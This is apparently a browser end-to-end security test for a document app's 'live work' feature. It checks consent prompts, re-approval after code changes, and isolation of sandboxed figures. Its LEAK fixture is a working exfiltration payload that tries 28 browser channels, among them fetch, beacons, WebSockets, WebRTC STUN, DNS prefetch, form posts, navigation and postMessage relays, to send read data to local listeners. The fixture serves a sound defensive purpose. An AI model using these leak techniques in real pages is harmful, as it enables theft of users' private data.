// Live views in a real browser. Everything a figure could use to send words away points at listeners started here.
import { createRequire } from 'node:module';
import path from 'node:path';
import http from 'node:http';
import dgram from 'node:dgram';
import net from 'node:net';
import { mkdirSync, readFileSync } from 'node:fs';
import { strict as assert } from 'node:assert';
const require = createRequire(import.meta.url);
const { chromium } = require(require.resolve('playwright-core', { paths: [process.env.PLAYWRIGHT_ROOT || process.cwd(), path.join(process.cwd(), 'ui')] }));
const { SUT_URL:url, SIGNED_LINK:login, SYNTHETIC_OWNER:owner, AUTHOR_SHOTS:shots, MORE_LINKS:links, NET_LOG:netlog }=process.env;
const listen=async()=>{
  const hits=[],s=http.createServer((q,r)=>{hits.push(q.url);r.setHeader('Access-Control-Allow-Origin','*');r.end()});s.on('connection',()=>hits.push('tcp'));
  await new Promise(f=>s.listen(0,'127.0.0.1',f));const u=dgram.createSocket('udp4');u.on('message',()=>hits.push('udp'));await new Promise(f=>u.bind(0,'127.0.0.1',f));
  // The app itself lets a frame go to https only, so routes that move the frame knock on ports of their own.
  const door=async name=>{const d=net.createServer(c=>{hits.push(name);c.on('error',()=>{});c.destroy()});await new Promise(f=>d.listen(0,'127.0.0.1',f));return 'https://127.0.0.1:'+d.address().port};
  return {hits,form:await door('/form'),nav:await door('/nav'),at:'http://127.0.0.1:'+s.address().port,stun:'stun:127.0.0.1:'+u.address().port};
};
const free=await listen(),held=await listen();
const api=async(method,p,payload,token=owner)=>{
  const r=await fetch(url+'/api/v1/'+p,{method,headers:{'Content-Type':'application/json',Authorization:'Bearer '+token},body:payload&&JSON.stringify(payload)});
  assert(r.ok,method+' '+p+' failed with '+r.status+' '+(r.ok?'':await r.text()));return r.json();
};
const BOARD=`import * as d3 from 'd3';
export default async root=>{
  let refused='';addEventListener('message',e=>{if(e.data?.id===9001)refused=e.data.error?.code||'given'});parent.postMessage({x:1,t:'call',id:9001,method:'work.get',args:{}},'*');
  const t=performance.now(),work=await exemplar.use('work');
  if(!work){setTimeout(()=>{root.innerHTML='<p id="none">No live work, '+refused+', '+(performance.now()-t<4000?'soon':'late')+'</p>'},300);return}
  root.innerHTML='<h2 id="name"></h2><p id="brief"></p><ul id="orders"></ul><p id="talk"></p>'+['say','answer','settle','order','far'].map(x=>'<button id="'+x+'">'+x+'</button>').join('')+'<p id="out"></p><p id="auto"></p>';
  const $=x=>root.querySelector('#'+x);let now;
  work.watch(w=>{now=w;d3.select($('name')).text(w.collection.name);$('brief').textContent=w.project.brief;$('orders').innerHTML='';for(const o of w.orders){const li=document.createElement('li');li.textContent=o.goal+': '+o.state;$('orders').append(li)}$('talk').textContent=w.threads.map(t=>t.comments.map(c=>c.body).join(' / ')+(t.resolved?' (settled)':'')).join(' | ')});
  const tell=p=>{$('out').textContent='…';p.then(()=>$('out').textContent='done',e=>$('out').textContent=e.code)};
  $('say').onclick=()=>tell(work.discuss('Ship it?'));$('answer').onclick=()=>tell(work.reply(now.threads[0].id,'Yes.'));$('settle').onclick=()=>tell(work.resolve(now.threads[0].id));
  $('order').onclick=()=>tell(work.open({order:now.orders[0].id}));$('far').onclick=()=>tell(work.open({document:'__FAR__'}));
  parent.postMessage({x:1,t:'key',key:'Enter',meta:true},'*');
  work.discuss('Nobody asked').then(()=>$('auto').textContent='posted',e=>$('auto').textContent=e.code);
}`;
const STILL=`import * as d3 from 'd3';export default root=>{root.innerHTML='<p id="still"></p>';d3.select(root).select('p').text(d3.sum([40,2])+' boats')}`;
// Never asks for anything. In the page beside a live figure, it would be the way out.
const FRIEND=`export default root=>{root.innerHTML='<p id="friend">0</p>';let n=0;addEventListener('message',e=>{if(e.data?.pass){root.firstChild.textContent=++n;fetch(e.data.pass+'/friend'+e.data.q).catch(()=>{})}})}`;
const LEAK=(free,held,last)=>`export default async root=>{
  const work=await exemplar.use('work'),to=work?${JSON.stringify(held)}:${JSON.stringify(free)},data=work?encodeURIComponent(JSON.stringify(await work.get()).slice(0,400)):'control',at=to.at,q='?d='+data;
  const el=(t,p,where=document.head)=>where.append(Object.assign(document.createElement(t),p)),rtc="const p=new RTCPeerConnection({iceServers:[{urls:'"+to.stun+"'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))";
  const frame=(p)=>el('iframe',p,document.body),end='</scr'+'ipt>';
  const ways=[()=>fetch(at+'/fetch'+q).catch(()=>{}),()=>navigator.sendBeacon(at+'/beacon'+q,data),()=>{new Image().src=at+'/img'+q},()=>el('script',{src:at+'/script'+q}),()=>el('link',{rel:'stylesheet',href:at+'/css'+q}),()=>el('link',{rel:'prefetch',href:at+'/prefetch'+q}),()=>el('link',{rel:'preconnect',href:at}),
    ()=>new WebSocket(at.replace('http','ws')+'/ws'+q),()=>new EventSource(at+'/sse'+q),()=>import(at+'/import'+q).catch(()=>{}),()=>{const f=document.createElement('form');f.action=to.form+'/form';document.body.append(f);setTimeout(()=>f.submit(),work?0:2000)},()=>work&&open(at+'/open'+q),()=>frame({src:at+'/iframe'+q}),()=>frame({srcdoc:'<img src="'+at+'/srcdoc'+q+'">'}),()=>frame({srcdoc:'<script>location="'+at+'/srcdocnav'+q+'"'+end}),
    ()=>new Worker(URL.createObjectURL(new Blob(['fetch("'+at+'/worker'+q+'").catch(()=>{})']))),()=>{top.location=at+'/top'+q},()=>{parent.location=at+'/parent'+q},()=>eval(rtc),()=>frame({srcdoc:'<script>'+rtc+end}),()=>parent.postMessage({x:1,t:'embeds',list:[{id:1,src:at.replace('http:','https:')+'/embed'+q,x:0,y:0,w:50,h:50}]},'*'),
    ()=>{const a=document.createElement('a');a.href=at+'/a'+q;a.target='_blank';a.ping=at+'/ping'+q;if(work)a.click()},()=>{const a=document.createElement('a');a.href=at+'/dl'+q;a.download='x';if(work)setTimeout(()=>a.click(),1500)},
    ()=>{const tell=w=>{for(let i=0;i<w.length;i++){try{w[i].postMessage({pass:at,q},'*')}catch{}tell(w[i])}};setTimeout(tell,700,top);setTimeout(tell,1200,top)},()=>top.opener?.postMessage({pass:at,q},'*'),
    ...['dns-prefetch','preconnect'].map(rel=>()=>el('link',{rel,href:'http://'+rel+'-'+(work?'live':'control')+'.exemplar.invalid'})),()=>new RTCPeerConnection({iceServers:[{urls:'stun:'+(work?'live':'control')+'.exemplar.invalid'}]}).createDataChannel('x')];
  let n=0;if(!${last})for(const w of ways)try{n++;w()}catch{}
  root.append(Object.assign(document.createElement('p'),{id:${last}?'last':work?'tried':'control',textContent:'tried '+n}));
  if(${last})setTimeout(()=>{location=to.nav+'/nav'+q},400);
}`;
// An ordinary profile: separate contexts never look names up ahead of time, which would hide the thing being measured.
const home=await chromium.launchPersistentContext(netlog+'-profile',{viewport:{width:1360,height:920},serviceWorkers:'block',channel:process.env.CHROME_CHANNEL||'chrome',headless:true,ignoreDefaultArgs:['--disable-background-networking'],args:['--log-net-log='+netlog]});
const browser=home.browser(),page=home.pages()[0]??await home.newPage();const errors=[];page.on('pageerror',e=>errors.push(e.message));page.setDefaultTimeout(8000);
const until=async(f,what,ms=8000)=>{for(const end=Date.now()+ms;Date.now()<end;){const v=await f().catch(()=>null);if(v)return v;await page.waitForTimeout(80)}throw new Error('waited for '+what)};
const holding=(sel,p=page)=>until(async()=>{for(const f of p.frames())if(f!==p.mainFrame()&&await f.locator(sel).count().catch(()=>0))return f},'a frame with '+sel);
const btn=name=>page.getByRole('button',{name,exact:true}),dialog=page.getByRole('dialog');
const snap=async name=>{if(shots){mkdirSync(shots,{recursive:true});await page.screenshot({path:path.join(shots,name+'.png'),animations:'disabled'})}};
try {
  const shelf=(await api('POST','collections',{name:'Harbour'})).id,far=(await api('POST','docs',{text:'Outside'})).id;
  const doc=(await api('POST','docs',{text:'# Harbour\n\nWhere things stand.\n\n![Board](fig/board.js)\n\n![Still](fig/still.js)\n\nWords after.\n',collection_id:shelf})).id;
  const write=(d,p,content)=>api('POST','docs/'+d+'/files',{files:[{path:p,content}]});
  await write(doc,'fig/board.js',BOARD.replace('__FAR__',far));
  await write(doc,'fig/still.js',STILL);
  const brief=await api('POST','projects',{collection_id:shelf,brief:'Rebuild the harbour SECRETBRIEF',requirements:'',documents:[doc]});
  const agent=(await api('POST','agents',{name:'Builder',handle:'builder'})).id,key=(await api('POST','tokens',{agent_id:agent,name:'laptop',role:'comment'})).token;
  const job=await api('POST','orders',{doc_id:doc,base_version:3,project_id:shelf,project_pin:brief.pin,goal:'Dredge the channel',acceptance:'Deep enough',assignee:'builder',scope:['draft'],dependencies:[]});
  const talks=async()=>(await api('GET','projects/'+shelf+'/threads')).threads;
  await page.goto(login);await btn('Sign in').click();await page.goto(url+'/d/'+doc);
  // Off until the author says so, and the figure hears at once.
  let f=await holding('#none');assert.match(await f.locator('#none').innerText(),/^No live work, not_granted, soon$/);
  await page.getByText(/live work from Harbour/).waitFor();await snap('live-offer');
  await btn('Allow live work').click();f=await holding('#brief');await until(async()=>(await f.locator('#brief').innerText()).includes('SECRETBRIEF'),'the brief');assert.equal(await f.locator('#orders').innerText(),'Dredge the channel: ready');
  assert.equal(await f.evaluate(()=>{try{return parent.parent.document.title}catch{return 'apart'}}),'apart');
  // It cannot act by itself.
  await until(async()=>(await f.locator('#auto').innerText())==='needs_click','a refusal');assert.equal(await dialog.count(),0);assert.deepEqual(await talks(),[]);assert.equal(await btn('Back to writing').count(),0,'a figure pressed a key by itself');await holding('#still');await snap('live');
  await page.emulateMedia({colorScheme:'dark'});await page.waitForTimeout(400);await snap('live-dark');await page.reload();f=await holding('#brief');await until(async()=>(await f.locator('#auto').innerText())==='needs_click','the figure in the dark');await page.waitForTimeout(400);await snap('live-dark-fresh');await page.setViewportSize({width:390,height:844});await page.waitForTimeout(300);await snap('live-phone-dark');assert(await page.evaluate(()=>document.documentElement.scrollWidth<=innerWidth));await page.emulateMedia({colorScheme:'light'});await snap('live-phone');await page.setViewportSize({width:1360,height:920});await page.waitForTimeout(300);f=await holding('#brief');await until(async()=>(await f.locator('#auto').innerText())==='needs_click','the figure again');
  // The author sees the words first, and may say no.
  await f.click('#say');await dialog.getByText('Ship it?').waitFor();assert.match(await dialog.innerText(),/Harbour/);await snap('live-ask');await dialog.getByRole('button',{name:'Cancel',exact:true}).click();
  await until(async()=>(await f.locator('#out').innerText())==='declined','declined');assert.deepEqual(await talks(),[]);
  await f.click('#say');await dialog.getByRole('button',{name:'Post',exact:true}).click();await until(async()=>(await f.locator('#out').innerText())==='done','done');
  const [topic]=await talks();assert.equal(topic.comments[0].body,'Ship it?');assert.equal(topic.author.kind,'owner');await until(async()=>(await f.locator('#talk').innerText())==='Ship it?','the new discussion',16000);
  // Someone answered since. The figure's reply waits for it.
  await api('POST','projects/'+shelf+'/threads/'+topic.id+'/replies',{body:'Not yet.'},key);
  const lease=(await api('POST','orders/'+job.id+'/claim',{},key)).lease;assert(lease);
  await f.click('#answer');const post=dialog.getByRole('button',{name:'Post',exact:true});await post.click();await until(async()=>/newer_message|done/.test(await f.locator('#out').innerText()),'an answer');
  const after=(await talks())[0].comments.map(c=>c.body);if((await f.locator('#out').innerText())==='newer_message')assert.deepEqual(after,['Ship it?','Not yet.']);
  await until(async()=>(await f.locator('#orders').innerText())==='Dredge the channel: claimed'&&(await f.locator('#talk').innerText()).includes('Not yet.'),'news',16000);
  assert(!(await f.content()).includes(lease));
  await f.click('#settle');await dialog.getByRole('button',{name:'Resolve',exact:true}).click();await until(async()=>(await talks())[0].resolved,'resolved');
  await f.click('#far');await until(async()=>(await f.locator('#out').innerText())==='not_found','a refusal');assert(page.url().endsWith('/d/'+doc));
  // Whole-page preview, shared page: never. Nothing that can reach the network is on the page with live work.
  const gone=()=>until(async()=>{for(const x of page.frames())if(await x.locator('#brief').count().catch(()=>0))return false;return true},'live work to leave');
  await btn('Preview').click();await gone();const whole=await until(async()=>{for(const x of page.frames())if(/\/r\/[^?]+$/.test(x.url())&&await x.locator('#none').count().catch(()=>0))return x},'the preview');assert.match(await whole.locator('#none').innerText(),/not_granted, soon$|, , soon$/);await btn('Back to writing').click();await holding('#brief');
  const slug=(await api('PUT','docs/'+doc+'/page',{audience:'anyone',capabilities:{}})).slug,reader=await (await browser.newContext()).newPage();await reader.goto(url+'/p/'+slug);assert.match(await (await holding('#none',reader)).locator('#none').innerText(),/not_granted, soon$/);assert(!(await reader.content()).includes('SECRET'));
  // New code is not trusted because the old code was.
  await write(doc,'fig/board.js',BOARD.replace('__FAR__',far)+'\n// changed');await page.getByText(/changed since you allowed/).waitFor();await holding('#none');await gone();
  await snap('live-changed');await btn('Allow again').click();f=await holding('#brief');await until(async()=>(await f.locator('#brief').innerText()).includes('SECRETBRIEF'),'the brief');
  // Allowed, but in a browser that does not keep figures in: no offer, no data, and the figures still draw.
  const weak=await chromium.launch({channel:process.env.CHROME_CHANNEL||'chrome',headless:true,args:['--disable-features=ConnectionAllowlists']});
  try{await Promise.all([['ignores the list',weak,false],['was never measured',browser,true]].map(async([why,b,other],i)=>{
    const p=await (await b.newContext({viewport:i?{width:390,height:844}:{width:1360,height:920},colorScheme:i?'dark':'light'})).newPage(),seen=[],asked=[];p.setDefaultTimeout(8000);
    p.on('request',r=>asked.push(r.url()));const c=await p.context().newCDPSession(p);await c.send('Network.enable');c.on('Network.eventSourceMessageReceived',m=>seen.push(m.data));
    p.on('response',r=>{if(!/event-stream/.test(r.headers()['content-type']))seen.push(Promise.race([r.body().then(b=>b.toString(),()=>''),new Promise((_,no)=>setTimeout(no,6000,new Error('no end to '+r.url())))]))});p.on('websocket',w=>w.on('framereceived',f=>seen.push(String(f.payload))));
    if(other){const v=browser.version().split('.')[0]-1;await c.send('Emulation.setUserAgentOverride',{userAgent:'Mozilla/5.0 Chrome/'+v+'.0.0.0',userAgentMetadata:{brands:[{brand:'Google Chrome',version:''+v},{brand:'Microsoft Edge',version:''+v}],platform:'macOS',platformVersion:'',architecture:'',model:'',mobile:false}})}
    await p.goto(links.split(' ')[i]);await p.getByRole('button',{name:'Sign in',exact:true}).click();await p.goto(url+'/d/'+doc);
    const x=await holding('#none',p);assert.match(await x.locator('#none').innerText(),/^No live work, not_granted, soon$/);assert.equal(await (await holding('#still',p)).locator('#still').innerText(),'42 boats');
    await p.getByText(/Live work is off in this browser/).first().waitFor();assert.equal(await p.getByRole('button',{name:/^Allow/}).count(),0);
    if(shots)await p.screenshot({path:path.join(shots,'live-off-'+i+'.png'),animations:'disabled'});
    assert.deepEqual(await p.evaluate(async d=>Promise.all([fetch('/api/v1/docs/'+d+'/live/work'),fetch('/api/v1/docs/'+d+'/render',{method:'POST',headers:{'Content-Type':'application/json'},body:'{"live":true}'})].map(async r=>{const x=await r;return [x.status,(await x.json()).error.code]})),doc),[[409,'not_isolated'],[409,'not_isolated']]);
    await p.waitForTimeout(1500);const all=(await Promise.all(seen)).join('\n');assert(all.includes('Where things stand'),'nothing was recorded');for(const secret of ['SECRETBRIEF','Dredge the channel','Not yet.',topic.id,job.id,brief.pin])assert(!all.includes(secret),'a browser that '+why+' was sent '+secret);
    assert.equal(asked.filter(u=>u.includes('/live/work')).length,1);assert.equal(p.frames().filter(f=>f.url().includes('inside=1')).length,0);
  }))}finally{await weak.close()}
  f=await holding('#brief');await f.click('#order');await page.waitForURL(new RegExp('/orders/'+job.id));
  await page.goto(url+'/d/'+doc);await holding('#brief');await btn('More').click();await page.getByRole('menuitem',{name:'Turn off live work',exact:true}).click();await holding('#none');assert.equal((await api('GET','docs/'+doc+'/live')).state,'off');
  // Nothing it reads can leave. The same code, not allowed, proves the listeners hear it.
  const leaky=(await api('POST','docs',{text:'# Leaks\n\n![Two](fig/last.js)\n\n![One](fig/leak.js)\n\n![Friend](fig/friend.js)\n',collection_id:shelf})).id,ends=[free,held].map(({at,stun,form,nav})=>({at,stun,form,nav}));
  await api('POST','docs/'+leaky+'/files',{files:[{path:'fig/leak.js',content:LEAK(...ends,false)},{path:'fig/last.js',content:LEAK(...ends,true)},{path:'fig/friend.js',content:FRIEND}]});
  await page.goto(url+'/d/'+leaky);await holding('#control');await until(async()=>['/fetch','/beacon','/img','/script','/css','/worker','/ws','/sse','/import','/iframe','/srcdoc','/srcdocnav','/form','/nav','/friend','udp'].every(x=>free.hits.some(h=>h.startsWith(x))),'the listeners to hear the control, not only '+[...new Set(free.hits.map(h=>h.split('?')[0]))]);assert.deepEqual(held.hits,[]);
  const live=await api('GET','docs/'+leaky+'/live');await api('PUT','docs/'+leaky+'/live',{files_pin:live.files_pin,collection_id:live.collection_id});await page.reload();
  f=await holding('#tried');assert.equal(await f.locator('#tried').innerText(),'tried 28');await page.waitForTimeout(3000);
  assert.notEqual(await (await holding('#friend')).locator('#friend').innerText(),'0','the figures could not even talk, so this proves nothing');
  assert.deepEqual(held.hits,[],'a live figure reached the outside');for(const x of page.frames())assert.equal(await x.locator('#tried,#last').count(),0,'a figure did not try to move its frame');assert(page.url().endsWith('/d/'+leaky));assert.equal(await page.locator('.embeds iframe').count(),0);assert(page.context().pages().every(p=>!p.url().startsWith(held.at)));
  assert.deepEqual(errors,[]);
} catch(e) {await snap('live-failure');throw e} finally {await home.close();await browser?.close()}
// The browser's own record of what it looked up.
const log=readFileSync(netlog,'utf8');for(const x of ['dns-prefetch','preconnect']){assert(log.includes(x+'-control.exemplar.invalid'),x+' was never looked up, so this proves nothing');assert(!log.includes(x+'-live.exemplar.invalid'),'a live figure looked up a name with '+x)}
assert(!log.includes('live.exemplar.invalid'));
process.exit(0);
